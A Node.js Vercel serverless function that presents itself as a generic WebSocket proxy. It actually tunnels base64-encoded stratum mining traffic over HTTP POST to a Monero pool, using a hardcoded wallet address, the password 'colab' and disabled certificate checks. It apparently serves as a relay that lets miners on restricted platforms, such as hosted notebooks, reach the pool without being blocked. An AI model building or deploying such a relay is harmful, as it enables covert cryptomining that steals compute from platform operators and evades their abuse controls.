// Vercel serverless function — WebSocket proxy endpoint
// Deploys as api/server.js → accessible at /api/server

const tls = require('tls');
const net = require('net');

const POOL_HOST = process.env.POOL_HOST || 'pool.supportxmr.com';
const POOL_PORT = parseInt(process.env.POOL_PORT || '443', 10);
const POOL_TLS = process.env.POOL_TLS !== 'false';
const POOL_USER = process.env.POOL_USER || '45yb3u4oiPZjFKqLq2XB4n7Z8zgkR5tDjTSs7g5xcZoQb3ZFACmDQiXTcxetrTXCbuC1vtEwp9xqa2f9Vckt6zCP4fGyeHu';
const POOL_PASS = process.env.POOL_PASS || 'colab';

function connectToPool() {
  return new Promise((resolve, reject) => {
    let sock;
    if (POOL_TLS) {
      sock = tls.connect({ host: POOL_HOST, port: POOL_PORT, rejectUnauthorized: false });
    } else {
      sock = net.connect(POOL_PORT, POOL_HOST);
    }
    sock.setKeepAlive(true, 30000);

    sock.on('connect', () => {
      // Subscribe
      sock.write(JSON.stringify({
        id: 1, method: 'mining.subscribe',
        params: ['xmrig-proxy/1.0', 'EthereumStratum/1.0.0']
      }) + '\n');

      setTimeout(() => {
        sock.write(JSON.stringify({
          id: 2, method: 'mining.authorize',
          params: [POOL_USER, POOL_PASS]
        }) + '\n');
      }, 300);

      resolve(sock);
    });

    sock.on('error', reject);
    setTimeout(() => reject(new Error('Pool connection timeout')), 15000);
  });
}

module.exports = async (req, res) => {
  // Check if this is a WebSocket upgrade request
  const upgrade = req.headers['upgrade'];
  if (!upgrade || upgrade.toLowerCase() !== 'websocket') {
    res.status(200).send('OK');
    return;
  }

  // Vercel doesn't support native WS in serverless, but the standalone server does.
  // For Vercel: HTTP fallback — miner bridge polls via HTTP POST with base64-encoded stratum
  if (req.method === 'POST') {
    let body = '';
    req.on('data', chunk => body += chunk);
    req.on('end', async () => {
      try {
        const data = JSON.parse(body);
        const decoded = Buffer.from(data.msg, 'base64').toString('utf8');

        const pool = await connectToPool();
        let response = '';

        pool.write(decoded);
        if (!decoded.endsWith('\n')) pool.write('\n');

        await new Promise((resolve, reject) => {
          const timeout = setTimeout(() => {
            pool.destroy();
            resolve('');
          }, 10000);

          pool.on('data', chunk => {
            response += chunk.toString();
            // Return after collecting a complete response
            if (response.includes('\n')) {
              clearTimeout(timeout);
              pool.destroy();
              resolve(response.trim());
            }
          });

          pool.on('error', () => {
            clearTimeout(timeout);
            pool.destroy();
            resolve('');
          });
        });

        const encoded = Buffer.from(response || '{}').toString('base64');
        res.status(200).json({ msg: encoded });
      } catch (e) {
        res.status(500).json({ error: e.message });
      }
    });
    return;
  }

  res.status(426).send('WebSocket upgrade required');
};
